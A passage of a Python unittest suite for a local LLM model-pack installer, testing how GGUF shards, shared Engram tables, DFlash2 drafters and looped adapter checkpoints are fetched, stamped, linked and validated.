            self.assertEqual(osmos_install.needed(m, ["q"], False), ["s1"])          # opt-in: not fetched without
            self.assertEqual(osmos_install.needed(m, ["q"], False, dflash2=True), ["s1", "df"])
            self.assertEqual(osmos_install.needed(m, ["t"], False, dflash2=True), ["s1"])
            cfg = layout.read_config(layout.lay(m, "q", models, [have], trust_size=False, abliterated=False, fetch=None))
            self.assertEqual(cfg["drafter"], "inline")                             # the default: the pack's own
            self.assertNotIn("drafter_feature", cfg)                               # (the inline head: no feature)
            self.assertFalse(os.path.exists(os.path.join(models, "q", "dflash-q-Q8_0.gguf")))
            cfg = layout.read_config(layout.lay(m, "q", models, [have], False, False, None, dflash2=True))
            pack = os.path.join(models, "q")
            self.assertEqual(cfg["drafter"], os.path.join(pack, "dflash-q-Q8_0.gguf"))  # the file, osmos.json's drafter
            self.assertEqual(os.path.realpath(cfg["drafter"]), os.path.realpath(df))
            self.assertEqual(cfg["drafter_feature"], "hc_mixed")  # the pack's feature for a file that records none
            for bad, why in (("stream_mean", "mean or hc_mixed"), (None, "mean or hc_mixed")):
                x = json.loads(json.dumps(m))
                x["packs"]["q"]["dflash2_feature"] = bad
                with self.assertRaisesRegex(manifest.ManifestError, why):
                    manifest.check(x)
            x = json.loads(json.dumps(m))
            x["packs"]["t"]["dflash2_feature"] = "mean"
            with self.assertRaisesRegex(manifest.ManifestError, "without a DFlash2 drafter"):
                manifest.check(x)
            x = json.loads(json.dumps(m))
            del x["packs"]["q"]["dflash2_feature"]  # (none stated: osmos.json's drafter_feature absent, the file's)
            cfg = layout.read_config(layout.lay(x, "q", os.path.join(d, "m2"), [have], False, False, None, dflash2=True))
            self.assertNotIn("drafter_feature", cfg)
            self.assertEqual(m["packs"]["q"]["drafter_kind"], "inline")             # (the manifest's pack untouched)
            self.assertEqual(manifest.with_dflash2("q", m["packs"]["q"])["drafter"], ["df"])
            self.assertEqual(manifest.with_dflash2("q", m["packs"]["q"])["drafter_kind"], "dflash2")
            bad = json.loads(json.dumps(m))
            bad["packs"]["q"].update(drafter=["df", "s1"], drafter_kind="dflash2")
            with self.assertRaisesRegex(manifest.ManifestError, "one file"):  # (a dflash2 drafter: one GGUF)
                manifest.check(bad)
            with self.assertRaisesRegex(layout.LayoutError, "no DFlash2 drafter"):
                layout.lay(m, "t", models, [have], False, False, None, dflash2=True)
            bad = json.loads(json.dumps(m))
            bad["packs"]["q"]["dflash2"] = "nope"
            with self.assertRaisesRegex(manifest.ManifestError, "dflash2"):
                manifest.check(bad)
            # refused before anything is fetched: a pack without one; beside --recur, unless this build runs a dflash2
            # drafter beside a looped adapter (manifest.RECUR_DRAFTERS)
            a = osmos_install.parser().parse_args(["t", "--dflash2"])
            with self.assertRaisesRegex(SystemExit, "no DFlash2 drafter"):
                osmos_install.dflash2_ask(m, a, None)
            a = osmos_install.parser().parse_args(["q", "--dflash2"])
            osmos_install.dflash2_ask(m, a, None)
            osmos_install.dflash2_ask(m, osmos_install.parser().parse_args(["t"]), {})  # (no --dflash2: nothing asked)
            osmos_install.dflash2_ask(m, a, {})  # (beside --recur: this build's RECUR_DRAFTERS, unpatched, takes dflash2)
            kept = manifest.RECUR_DRAFTERS
            try:
                manifest.RECUR_DRAFTERS = tuple(k for k in kept if k != "dflash2")
                with self.assertRaisesRegex(SystemExit, "beside a looped adapter"):
                    osmos_install.dflash2_ask(m, a, {})
                manifest.RECUR_DRAFTERS = tuple(k for k in kept if k != "dflash2") + ("dflash2",)
                osmos_install.dflash2_ask(m, a, {})
            finally:
                manifest.RECUR_DRAFTERS = kept

    def test_66_stamped_table_zero_copy(self):
        with tempfile.TemporaryDirectory() as d:  # a table already stamped [6, 6]: linked as
            have, models = os.path.join(d, "have"), os.path.join(d, "models")  # -00006-of-00006, no engram/ copy
            os.makedirs(have)
            shards = []
            for i in (1, 2, 3, 4, 5):
                p = os.path.join(have, f"M-0000{i}-of-00006.gguf")
                gguf(p, i, 6, b"w%d" % i * 500)
                shards.append(p)
            table = os.path.join(have, "engram.gguf_file")
            gguf(table, 6, 6, b"t" * 3000)
            files = {f"s{i}": entry(p) for i, p in enumerate(shards, 1)}
            files["tab"] = entry(table, stamp=[6, 6])
            m = {"version": 1, "rig": RIG_PIN, "files": files,
                 "packs": {"p": {"title": "t", "shards": [f"s{i}" for i in (1, 2, 3, 4, 5)],
                                 "table": {"file": "tab", "slot": [6, 6]},
                                 "picks": None, "drafter": [], "overlay": None, "rig": ROW,
                                 "settings": {"max_context": 1048576}}}}
            manifest.check(m)
            layout.lay(m, "p", models, [have], trust_size=False, abliterated=False, fetch=None)
            pack = os.path.join(models, "p")
            t6 = os.path.join(pack, "M-00006-of-00006.gguf")
            self.assertTrue(os.path.islink(t6))
            self.assertEqual(stamp.read(t6), (6, 6))
            self.assertEqual(os.path.realpath(t6), os.path.realpath(table))
            self.assertFalse(os.path.exists(os.path.join(models, "engram")))

    def test_shared_fetched_table_two_slots(self):
        # 1. Single-pack fetched install re-stamps unclaimed cache file in place (zero extra disk on ext4)
        for pub in ([1, 1], [6, 6]):
            with tempfile.TemporaryDirectory() as d:
                cache, models = os.path.join(d, "cache"), os.path.join(d, "models")
                os.makedirs(cache)
                s5 = [os.path.join(cache, f"B-0000{i}-of-00005.gguf") for i in (1, 2, 3, 4)]
                for i, p in enumerate(s5, 1):
                    gguf(p, i, 5, b"b%d" % i * 400)
                table = os.path.join(cache, "engram.gguf_file")
                gguf(table, pub[0], pub[1], b"e" * 3000)
                tab_sha = sha(table)
                files = {f"b{i}": entry(p) for i, p in enumerate(s5, 1)}
                files["tab"] = entry(table, stamp=pub)
                m = {"version": 1, "rig": RIG_PIN, "files": files, "packs": {
                    "p5": {"title": "p5", "shards": [f"b{i}" for i in (1, 2, 3, 4)],
                           "table": {"file": "tab", "slot": [5, 5]}, "picks": None, "drafter": [],
                           "overlay": None, "rig": dict(ROW, id="t5"), "settings": {"max_context": 1048576}}}}
                manifest.check(m)
                fetch = lambda e: os.path.join(cache, os.path.basename(e["path"]))
                layout.lay(m, "p5", models, [], trust_size=False, abliterated=False, fetch=fetch)
                t5 = os.path.join(models, "p5", "B-00005-of-00005.gguf")
                self.assertEqual(stamp.read(t5), (5, 5))
                self.assertEqual(os.path.realpath(t5), os.path.realpath(table))   # stamped in place, no copy
                self.assertFalse(os.path.exists(os.path.join(models, "engram")))
                self.assertEqual(stamp.canonical_sha256(table, tuple(pub)), tab_sha)

        # 2. Two-slot installs (both orders: p6 then p5, and p5 then p6) keep both packs valid
        for order in (("p6", "p5"), ("p5", "p6")):
            with tempfile.TemporaryDirectory() as d:
                cache, models = os.path.join(d, "cache"), os.path.join(d, "models")
                os.makedirs(cache)
                s6 = [os.path.join(cache, f"A-0000{i}-of-00006.gguf") for i in (1, 2, 3, 4, 5)]
                s5 = [os.path.join(cache, f"B-0000{i}-of-00005.gguf") for i in (1, 2, 3, 4)]
                for i, p in enumerate(s6, 1):
                    gguf(p, i, 6, b"a%d" % i * 400)
                for i, p in enumerate(s5, 1):
                    gguf(p, i, 5, b"b%d" % i * 400)
                table = os.path.join(cache, "engram.gguf_file")
                gguf(table, 6, 6, b"e" * 3000)
                tab_sha = sha(table)
                files = {f"a{i}": entry(p) for i, p in enumerate(s6, 1)}
                files.update({f"b{i}": entry(p) for i, p in enumerate(s5, 1)})
                files["tab"] = entry(table, stamp=[6, 6])
                m = {"version": 1, "rig": RIG_PIN, "files": files, "packs": {
                    "p6": {"title": "p6", "shards": [f"a{i}" for i in (1, 2, 3, 4, 5)],
                           "table": {"file": "tab", "slot": [6, 6]}, "picks": None, "drafter": [],
                           "overlay": None, "rig": ROW, "settings": {"max_context": 1048576}},
                    "p5": {"title": "p5", "shards": [f"b{i}" for i in (1, 2, 3, 4)],
                           "table": {"file": "tab", "slot": [5, 5]}, "picks": None, "drafter": [],
                           "overlay": None, "rig": dict(ROW, id="t5"), "settings": {"max_context": 1048576}}}}
                manifest.check(m)
                fetch = lambda e: os.path.join(cache, os.path.basename(e["path"]))
                for pid in order:
                    layout.lay(m, pid, models, [], trust_size=False, abliterated=False, fetch=fetch)
                t6 = os.path.join(models, "p6", "A-00006-of-00006.gguf")
                t5 = os.path.join(models, "p5", "B-00005-of-00005.gguf")
                self.assertEqual(stamp.read(t6), (6, 6))
                self.assertEqual(stamp.read(t5), (5, 5))
                self.assertEqual(stamp.canonical_sha256(t6, (6, 6)), tab_sha)
                self.assertEqual(stamp.canonical_sha256(t5, (6, 6)), tab_sha)

    def test_ds4_external_engram_prestamped_cache(self):
        # External "engram" on 5-shard & 6-shard packs: reuses an already-stamped cache file via canonical SHA-256
        # without re-stamping or copying, and writes cfg["engram"] for both packs.
        with tempfile.TemporaryDirectory() as d:
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            s6 = [os.path.join(have, f"A-0000{i}-of-00006.gguf") for i in (1, 2, 3, 4, 5)]
            s5 = [os.path.join(have, f"B-0000{i}-of-00005.gguf") for i in (1, 2, 3, 4)]
            for i, p in enumerate(s6, 1):
                gguf(p, i, 6, b"a%d" % i * 400)
            for i, p in enumerate(s5, 1):
                gguf(p, i, 5, b"b%d" % i * 400)
            table = os.path.join(have, "engram-MXFP8.gguf_file")
            gguf(table, 1, 1, b"e" * 3000)
            files = {f"a{i}": entry(p) for i, p in enumerate(s6, 1)}
            files.update({f"b{i}": entry(p) for i, p in enumerate(s5, 1)})
            files["tab"] = entry(table, stamp=[1, 1])  # published as [1, 1]
            # Simulate an existing user whose v0.30.0-0.30.2 installer previously re-stamped the file to [5, 5]
            stamp.write(table, 5, 5)
            raw_before = sha(table)
            m = {"version": 1, "rig": RIG_PIN, "files": files, "packs": {
                "p6": {"title": "p6", "shards": [f"a{i}" for i in (1, 2, 3, 4, 5)],
                       "table": None, "engram": "tab", "picks": None, "drafter": [],
                       "overlay": None, "rig": ROW, "settings": {"max_context": 1048576}},
                "p5": {"title": "p5", "shards": [f"b{i}" for i in (1, 2, 3, 4)],
                       "table": None, "engram": "tab", "picks": None, "drafter": [],
                       "overlay": None, "rig": dict(ROW, id="t5"), "settings": {"max_context": 1048576}}}}
            manifest.check(m)
            for pid in ("p6", "p5"):
                cfg = layout.read_config(layout.lay(m, pid, models, [have], trust_size=False,
                                                    abliterated=False, fetch=None))
                self.assertEqual(os.path.realpath(cfg["engram"]), os.path.realpath(table))
            self.assertEqual(sha(table), raw_before)  # untouched on disk
            self.assertFalse(os.path.exists(os.path.join(models, "engram")))  # zero copies

    def test_ds4_external_engram_drops_stale_table(self):
        # 0.30.3: a pack laid out by 0.30.0-0.30.2 (the Engram stamped as its last shard slot, a copy under
        # <models>/engram/ for a --have file) laid out again with "engram": the slot's link dropped, and the copy with it
        # once no pack links it - unless a config frozen for an older version still reads the slot (its row runs it)
        def setup(d):
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            s5 = [os.path.join(have, f"B-0000{i}-of-00005.gguf") for i in (1, 2, 3, 4)]
            for i, p in enumerate(s5, 1):
                gguf(p, i, 5, b"b%d" % i * 400)
            table = os.path.join(have, "engram-MXFP8.gguf_file")
            gguf(table, 1, 1, b"e" * 3000)
            files = {f"b{i}": entry(p) for i, p in enumerate(s5, 1)}
            files["tab"] = entry(table, stamp=[1, 1])
            pk = {"title": "p", "shards": [f"b{i}" for i in (1, 2, 3, 4)], "picks": None, "drafter": [],
                  "overlay": None, "rig": ROW, "settings": {}}
            old = {"version": 1, "rig": RIG_PIN, "files": files,
                   "packs": {"p": dict(pk, table={"file": "tab", "slot": [5, 5]}),
                             "q": dict(pk, table={"file": "tab", "slot": [5, 5]}, rig=dict(ROW, id="q"))}}
            new = {"version": 1, "rig": RIG_PIN, "files": files,
                   "packs": {"p": dict(pk, table=None, engram="tab"),
                             "q": dict(pk, table=None, engram="tab", rig=dict(ROW, id="q"))}}
            manifest.check(old), manifest.check(new)
            layout.lay(old, "p", models, [have], trust_size=False, abliterated=False, fetch=None)
            slot = os.path.join(models, "p", "B-00005-of-00005.gguf")
            copy = os.path.realpath(slot)
            self.assertEqual(os.path.dirname(copy), os.path.realpath(os.path.join(models, "engram")))
            return models, have, old, new, slot, copy, table

        def relay(models, have, new, pid="p"):
            return layout.read_config(layout.lay(new, pid, models, [have], trust_size=False, abliterated=False,
                                                 fetch=None))

        with tempfile.TemporaryDirectory() as d:  # the slot and its copy dropped; the user's file never touched
            models, have, old, new, slot, copy, table = setup(d)
            before = sha(table)
            cfg = relay(models, have, new)
            self.assertFalse(os.path.lexists(slot))
            self.assertFalse(os.path.exists(copy))
            self.assertEqual(os.path.realpath(cfg["engram"]), os.path.realpath(table))
            self.assertEqual(sha(table), before)
        with tempfile.TemporaryDirectory() as d:  # a row on an older version: its frozen config reads the slot
            models, have, old, new, slot, copy, table = setup(d)
            frozen = os.path.join(models, "p", "osmos.0.30.2.json")
            shutil.copy(os.path.join(models, "p", "osmos.json"), frozen)
            relay(models, have, new)
            self.assertTrue(os.path.islink(slot))
            self.assertTrue(os.path.exists(copy))
            moved = dict(layout.read_config(frozen), engram="x")  # (its row moved on: its frozen config names one)
            with open(frozen, "w", encoding="utf-8") as f:
                json.dump(moved, f)
            relay(models, have, new)
            self.assertFalse(os.path.lexists(slot))
            self.assertFalse(os.path.exists(copy))
        with tempfile.TemporaryDirectory() as d:  # another pack still links the copy: the slot dropped, the copy kept
            models, have, old, new, slot, copy, table = setup(d)
            layout.lay(old, "q", models, [have], trust_size=False, abliterated=False, fetch=None)
            self.assertEqual(os.path.realpath(os.path.join(models, "q", "B-00005-of-00005.gguf")), copy)
            relay(models, have, new)
            self.assertFalse(os.path.lexists(slot))
            self.assertTrue(os.path.exists(copy))
            relay(models, have, new, "q")
            self.assertFalse(os.path.exists(copy))
        with tempfile.TemporaryDirectory() as d:  # a file of the user's in the slot (no link): never removed
            models, have, old, new, slot, copy, table = setup(d)
            os.remove(slot)
            put(slot, b"mine")
            relay(models, have, new)
            self.assertTrue(os.path.isfile(slot))

    def test_table_copy_disk_estimate_and_error(self):
        with tempfile.TemporaryDirectory() as d:
            models = os.path.join(d, "models")
            src = os.path.join(d, "engram.gguf_file")
            gguf(src, 6, 6, b"e" * 3000)
            sz = os.path.getsize(src)
            m = {"files": {"tab": {"repo": "o/r", "revision": "a" * 40, "path": "engram.gguf_file",
                                   "bytes": sz, "sha256": sha(src), "stamp": [6, 6]}},
                 "packs": {
                     "p6": {"table": {"file": "tab", "slot": [6, 6]}},
                     "p5": {"table": {"file": "tab", "slot": [5, 5]}},
                 }}
            # Single-pack fetched install (even p5 on [6,6] table): in-place re-stamp -> 0 copy bytes on ext4
            self.assertEqual(osmos_install.table_copy_bytes(m, ["p6"], models, {}, reflink=False), 0)
            self.assertEqual(osmos_install.table_copy_bytes(m, ["p5"], models, {}, reflink=False), 0)
            # Two conflicting slots in one run: ext4 counts the copy, btrfs (reflink=True) costs 0
            self.assertEqual(osmos_install.table_copy_bytes(m, ["p6", "p5"], models, {}, reflink=False), sz)
            self.assertEqual(osmos_install.table_copy_bytes(m, ["p5", "p6"], models, {}, reflink=False), sz)
            self.assertEqual(osmos_install.table_copy_bytes(m, ["p6", "p5"], models, {}, reflink=True), 0)
            # --have file with mismatched slot: never mutated -> counts copy on ext4
            self.assertEqual(osmos_install.table_copy_bytes(m, ["p5"], models, {"tab": src}, reflink=False), sz)
            self.assertEqual(osmos_install.table_copy_bytes(m, ["p6"], models, {"tab": src}, reflink=False), 0)
            # Cached file already claimed by installed p6 -> installing p5 alone must count the copy on ext4
            cached = os.path.join(models, ".hf", "o--r", "engram.gguf_file")
            os.makedirs(os.path.dirname(cached), exist_ok=True)
            shutil.copyfile(src, cached)
            os.makedirs(os.path.join(models, "p6"), exist_ok=True)
            os.symlink(cached, os.path.join(models, "p6", "A-00006-of-00006.gguf"))
            self.assertEqual(osmos_install.table_copy_bytes(m, ["p5"], models, {}, reflink=False), sz)
            # Clean LayoutError (and no partial file left) if cp fails (e.g. ENOSPC on ext4)
            s5 = os.path.join(d, "B-00001-of-00005.gguf")
            gguf(s5, 1, 5, b"b" * 400)
            m2 = {"version": 1, "rig": RIG_PIN, "files": {"s1": entry(s5), "tab": m["files"]["tab"]},
                  "packs": {"p5": {"title": "p5", "shards": ["s1"], "table": {"file": "tab", "slot": [5, 5]},
                                   "picks": None, "drafter": [], "overlay": None, "rig": ROW, "settings": {}}}}
            def fail_cp(cmd, **kw):
                open(cmd[-1], "wb").write(b"partial")
                raise subprocess.CalledProcessError(1, cmd)
            with mock.patch.object(layout.subprocess, "run", side_effect=fail_cp):
                with self.assertRaisesRegex(layout.LayoutError, "could not copy Engram"):
                    layout.lay(m2, "p5", models, [], trust_size=False, abliterated=False,
                               fetch=lambda e: cached if e["path"] == "engram.gguf_file" else s5)
            self.assertFalse(os.path.exists(layout.table_copy_path(models, m["files"]["tab"], (5, 5))))

    def test_missing_unpublished_refused(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "x.bin")
            put(p, b"x")
            m = {"version": 1, "rig": RIG_PIN, "files": {"pk": entry(p, repo="me/osmos", revision=None)},
                 "packs": {"p": {"title": "t", "shards": ["pk"], "table": None, "picks": None, "drafter": [],
                                 "overlay": None, "rig": ROW, "settings": {}}}}
            manifest.check(m)
            with self.assertRaisesRegex(layout.LayoutError, "not published"):
                layout.lay(m, "p", os.path.join(d, "models"), [], trust_size=False, abliterated=False, fetch=None)


def gguf_tensors(path, texts, tensors, align=32):
    """a GGUF v3: string values {key: text} (a model's general.architecture; a later shard's none; a patch's
    general.encrypt_type), then tensors [(name, dims, type, data)] at `align` (as llama.cpp lays them)"""
    def s(t):
        b = t.encode()
        return struct.pack("<Q", len(b)) + b
    if isinstance(texts, str):
        texts = {"general.architecture": texts}
    texts = texts or {}
    kv = b"".join(s(k) + (struct.pack("<II", 4, v) if isinstance(v, int) else struct.pack("<I", 8) + s(v))
                  for k, v in texts.items())
    head = b"GGUF" + struct.pack("<IQQ", 3, len(tensors), len(texts)) + kv
    info, blob = b"", b""
    for name, dims, ty, data in tensors:
        blob += b"\0" * (-len(blob) % align)
        info += s(name) + struct.pack("<I", len(dims)) + b"".join(struct.pack("<Q", d) for d in dims)
        info += struct.pack("<IQ", ty, len(blob))
        blob += data
    body = head + info
    with open(path, "wb") as f:
        f.write(body + b"\0" * (-len(body) % align) + blob)


def read_tensors(path):
    """{name: (dims, type, data)} of a GGUF v3 - read apart from the converter's own reader"""
    with open(path, "rb") as f:
        b = f.read()
    o = 4 + 4
    n_t, n_kv = struct.unpack_from("<QQ", b, o)
    o += 16
    align = 32

    def take(fmt):
        nonlocal o
        v = struct.unpack_from(fmt, b, o)
        o += struct.calcsize(fmt)
        return v[0] if len(v) == 1 else v

    def text():
        nonlocal o
        n = take("<Q")
        t = b[o:o + n].decode()
        o += n
        return t
    for _ in range(n_kv):
        k, ty = text(), take("<I")
        if ty == 8:
            text()
        elif ty == 4:
            v = take("<I")
            align = v if k == "general.alignment" else align
        elif ty == 6:
            take("<f")
        else:
            raise AssertionError(f"a value type the test does not read: {ty}")
    infos = []
    for _ in range(n_t):
        name, nd = text(), take("<I")
        dims = [take("<Q") for _ in range(nd)]
        ty, off = take("<I"), take("<Q")
        infos.append((name, dims, ty, off))
    start = o + (-o % align)
    ends = sorted(off for *_, off in infos) + [len(b) - start]
    out = {}
    for name, dims, ty, off in infos:
        nxt = min(e for e in ends if e > off)
        out[name] = (dims, ty, b[start + off:start + nxt])
    return out


PATCH_KV = {"general.abliterated_by": "Huihui.ai", "general.encrypt_type": "xor"}  # the real patch's (no architecture)


class Recur(unittest.TestCase):
    """a pack's looped adapter, opt-in (--recur; DeepSeek's R5-A): its checkpoint's six files fetched at the pinned commit,
    laid out as the checkpoint's own tree under <pack>/recur/, osmos.json's recur object naming it with the checkpoint's
    passes and omega"""

    NAMES = ["loop.json", "entry.safetensors", "core/adapter_config.json", "core/adapter.safetensors",
             "coda/adapter_config.json", "coda/adapter.safetensors"]

    def test_real_qwen4(self):
        """Qwen4's alesha-v3 adapters: Jason Titus's (the default, T 3) and xupremix's (T 2), each a checkpoint and its
        sidecar at its repo's top, pinned; both Qwen4 packs name them"""
        m = manifest.load(REAL)
        v3 = m["recur"]["alesha-v3-qwen4"]
        self.assertEqual((v3["format"], v3["default"], sorted(v3["checkpoints"])), ("alesha-v3", "titus", ["titus", "xupremix"]))
        for ck, (repo, rev, names, passes, mb) in {
                "titus": ("sliderforthewin/Looped-Qwen4-35B-A3B", "7b08957d6bf36562a825e3c248285c37f6c361b6",
                          ["ckpt_best_alesha_v3.safetensors", "ckpt_best_alesha_v3.json"], 3, 104),
                "xupremix": ("xupremix/Looped-Qwen4-35B-A3B", "563e1c1591295459db4050ba9937d5b64eacfbcc",
                             ["ckpt_final.safetensors", "ckpt_final.json"], 2, 218)}.items():
            c = v3["checkpoints"][ck]
            self.assertEqual((c["root"], c["passes"], c["cd"]), ("", passes, 0), ck)
            self.assertEqual([m["files"][f]["path"] for f in c["files"]], names, ck)
            self.assertEqual({(m["files"][f]["repo"], m["files"][f]["revision"]) for f in c["files"]}, {(repo, rev)}, ck)
            self.assertEqual(sum(m["files"][f]["bytes"] for f in c["files"]) // 10 ** 6, mb, ck)
            self.assertEqual(manifest.recur_checkpoint(v3, c, m), names[0], ck)
        for pid in ("qwen4-35b-a3b-q4", "qwen4-35b-a3b-fp8", "qwen4-35b-a3b-gsq-iq3xxs", "osmos35b"):
            self.assertEqual(m["packs"][pid]["recur"], ["alesha-v3-qwen4", "loop4hc"], pid)
            self.assertEqual(osmos_install.needed(m, [pid], False, recur={})[-2:], v3["checkpoints"]["titus"]["files"])
            self.assertTrue(manifest.drafter_beside(m["packs"][pid], {}), pid)  # (its inline MTP head beside the adapter)
        pid = "qwen4-35b-a3b-gsq-iq3xxs"  # --dflash2 --recur: its DFlash2 drafter beside Titus's loop, fetched with it
        df = m["packs"][pid]["dflash2"]
        self.assertEqual(m["packs"][pid]["drafter_kind"], "inline")
        osmos_install.dflash2_ask(m, osmos_install.parser().parse_args([pid, "--dflash2"]), {})
        ids = osmos_install.needed(m, [pid], False, recur={}, dflash2=True)
        self.assertIn(df, ids)
        self.assertEqual(ids[-2:], v3["checkpoints"]["titus"]["files"])
        self.assertNotIn(df, osmos_install.needed(m, [pid], False, recur={}))  # (opt-in: the inline head otherwise)

    def test_v3_laid_out(self):
        """an alesha-v3 checkpoint laid out as its two files under <pack>/recur/, osmos.json's recur path the
        .safetensors (the loader tells the format by its sidecar); a checkpoint without its sidecar refused"""
        with tempfile.TemporaryDirectory() as d:
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            shard = os.path.join(have, "M-00001-of-00001.gguf")
            gguf(shard, 1, 1, b"w" * 500)
            files = {"s": entry(shard)}
            for n in ("ckpt.safetensors", "ckpt.json", "other.json"):
                p = os.path.join(have, n)
                put(p, n.encode())
                files[n] = dict(entry(p), path=n)
            ck = {"root": "", "passes": 3, "cd": 0, "files": ["ckpt.safetensors", "ckpt.json"]}
            m = {"version": 1, "rig": RIG_PIN, "files": files,
                 "recur": {"v": {"title": "t", "format": "alesha-v3", "since": "999.0.0", "default": "a",
                                 "checkpoints": {"a": ck}}},
                 "packs": {"p": {"title": "t", "shards": ["s"], "table": None, "picks": None, "drafter": [],
                                 "overlay": None, "recur": "v", "rig": ROW, "settings": {"max_context": 4096}}}}
            out = layout.lay(m, "p", models, [have], False, False, None, recur={})
            pack = os.path.join(models, "p")
            self.assertEqual(layout.read_config(out)["recur"],
                             {"path": os.path.join(pack, "recur", "ckpt.safetensors"), "passes": 3, "cd": 0})
            self.assertEqual(open(os.path.join(pack, "recur", "ckpt.json"), "rb").read(), b"ckpt.json")
            for bad in (["ckpt.safetensors"], ["ckpt.safetensors", "other.json"]):
                with self.assertRaisesRegex(manifest.ManifestError, "alesha-v3's"):
                    manifest.check(dict(m, recur={"v": dict(m["recur"]["v"], checkpoints={"a": dict(ck, files=bad)})}))

    def fixture(self, d):
        have, models = os.path.join(d, "have"), os.path.join(d, "models")
        os.makedirs(have)
        shard = os.path.join(have, "M-00001-of-00001.gguf")
        gguf(shard, 1, 1, b"w" * 500)
        dr = os.path.join(have, "draft.bin")
        put(dr, b"draft" * 16)
        files, cks = {"s": entry(shard), "dr": entry(dr)}, {}
        for ck, (passes, cd) in {"c250": (2, 0.3), "c300": (2, 0)}.items():
            ids = []
            for n in self.NAMES:
                p = os.path.join(have, f"{ck}-" + n.replace("/", "-"))
                put(p, (ck + n).encode())
                fid = f"{ck}-{n}"
                files[fid] = dict(entry(p), path=f"checkpoints/{ck}/{n}")
                ids.append(fid)
            cks[ck] = {"root": f"checkpoints/{ck}/", "passes": passes, "cd": cd, "files": ids}
        m = {"version": 1, "rig": RIG_PIN, "files": files,
             "recur": {"r": {"title": "t", "format": "r5a", "since": "999.0.0", "default": "c250", "checkpoints": cks}},
             "packs": {"p": {"title": "t", "shards": ["s"], "table": None, "picks": None, "drafter": ["dr"], "overlay": None,
                             "recur": "r", "rig": ROW, "settings": {"max_context": 4096}},
                       "q": {"title": "t", "shards": ["s"], "table": None, "picks": None, "drafter": [], "overlay": None,
                             "rig": dict(ROW, id="q"), "settings": {"max_context": 4096}}}}
        return have, models, manifest.check(m)

    def test_laid_out(self):
        with tempfile.TemporaryDirectory() as d:
            have, models, m = self.fixture(d)
            out = layout.lay(m, "p", models, [have], False, False, None)   # (no --recur: none; drafter kept)
            cfg0 = layout.read_config(out)
            self.assertNotIn("recur", cfg0)
            self.assertIn("drafter", cfg0)
            self.assertFalse(os.path.exists(os.path.join(models, "p", "recur")))
            out = layout.lay(m, "p", models, [have], False, False, None, recur={})
            cfg, pack = layout.read_config(out), os.path.join(models, "p")
            self.assertEqual(cfg["recur"], {"path": os.path.join(pack, "recur"), "passes": 2, "cd": 0.3})
            self.assertEqual(cfg["drafter"], cfg0["drafter"])  # (DSpark beside the adapter: its taps outside the core)
            self.assertIn("dr", osmos_install.needed(m, ["p"], False, recur={}))
            self.assertIn("dr", osmos_install.needed(m, ["p"], False, recur=None))
            for kind, beside in (("dspark", True), ("inline", True), ("mtp", True), ("dflash2", True), ("dflash", False),
                                 ("dfly", False)):
                self.assertEqual(manifest.drafter_beside({"drafter_kind": kind}, {}), beside, kind)  # (DSpark, Qwen MTP, DFlash2)
                self.assertTrue(manifest.drafter_beside({"drafter_kind": kind}, None), kind)
            for n in self.NAMES:
                self.assertEqual(open(os.path.join(pack, "recur", n), "rb").read(), b"c250" + n.encode(), n)
            out = layout.lay(m, "p", models, [have], False, False, None,   # (the full-precision checkpoint, T 3)
                             recur={"checkpoint": "c300", "passes": 3})
            self.assertEqual(layout.read_config(out)["recur"], {"path": os.path.join(pack, "recur"), "passes": 3, "cd": 0})
            self.assertEqual(open(os.path.join(pack, "recur", "loop.json"), "rb").read(), b"c300loop.json")
            out = layout.lay(m, "p", models, [have], False, False, None, recur={"cd": 0.5})
            self.assertEqual(layout.read_config(out)["recur"]["cd"], 0.5)
            with self.assertRaisesRegex(layout.LayoutError, "no recur"):
                layout.lay(m, "q", models, [have], False, False, None, recur={})
            with self.assertRaisesRegex(layout.LayoutError, "c9"):
                layout.lay(m, "p", models, [have], False, False, None, recur={"checkpoint": "c9"})
            with self.assertRaisesRegex(layout.LayoutError, "passes"):
                layout.lay(m, "p", models, [have], False, False, None, recur={"passes": 9})

    def test_asked(self):
        with tempfile.TemporaryDirectory() as d:
            _, _, m = self.fixture(d)
            ask = lambda *argv: osmos_install.recur_ask(m, osmos_install.parser().parse_args(list(argv)))  # noqa: E731
            self.assertIsNone(ask("p"))
            self.assertEqual(ask("p", "--recur"), {"checkpoint": None, "passes": None, "cd": None, "prompt_split": None})
            self.assertEqual(ask("p", "--recur", "c300", "--recur-passes", "3", "--recur-cd", "0.25"),
                             {"checkpoint": "c300", "passes": 3, "cd": 0.25, "prompt_split": None})
            for argv, why in ((("p", "--recur-passes", "2"), "nothing without"), (("p", "--recur-cd", "0.3"), "nothing without"),
                              (("p", "--recur-prompt-split"), "nothing without"),
                              (("p", "--recur", "--recur-prompt-split"), "Prompt-Split: not r5a's"),
                              (("q", "--recur"), "no recur"), (("p", "--recur", "c9"), "c9"),
                              (("--recur",), "pack"), (("--recur", "p"), "pack"),
                              (("p", "--recur", "--rig"), "999.0.0")):  # (a release past this checkout's)
                with self.assertRaisesRegex(SystemExit, why, msg=argv):
                    ask(*argv)
            self.assertIsNotNone(ask("p", "--recur", "--rig", "--rig-dev"))
            with self.assertRaisesRegex(SystemExit, "--recur --npu p: a looped core"):  # (T 2: no NPU beside it)
                ask("p", "--recur", "--npu")
            self.assertEqual(ask("p", "--recur", "--recur-passes", "1", "--npu")["passes"], 1)  # (T 1: the stock model)
            for bad in ("0", "9", "x"):
                with self.assertRaises(argparse.ArgumentTypeError):
                    osmos_install.recur_passes(bad)
            for bad in ("nan", "inf", "x"):
                with self.assertRaises(argparse.ArgumentTypeError):
                    osmos_install.recur_cd(bad)

    def test_manifest_checks(self):
        with tempfile.TemporaryDirectory() as d:
            _, _, m = self.fixture(d)
            for edit, why in ((lambda x: x["packs"]["p"].update(recur="nope"), "not an adapter"),
                              (lambda x: x["recur"]["r"].update(default="nope"), "default"),
                              (lambda x: x["recur"]["r"].update(format="v3"), "format"),
                              (lambda x: x["recur"]["r"].update(since="soon"), "since"),
                              (lambda x: x["recur"]["r"]["checkpoints"]["c250"].update(passes=9), "passes"),
                              (lambda x: x["recur"]["r"]["checkpoints"]["c250"].update(cd="0.3"), "cd"),
                              (lambda x: x["recur"]["r"]["checkpoints"]["c250"].update(root="other/"), "not under"),
                              (lambda x: x["recur"]["r"]["checkpoints"]["c250"].update(files=["nope"]), "published file"),
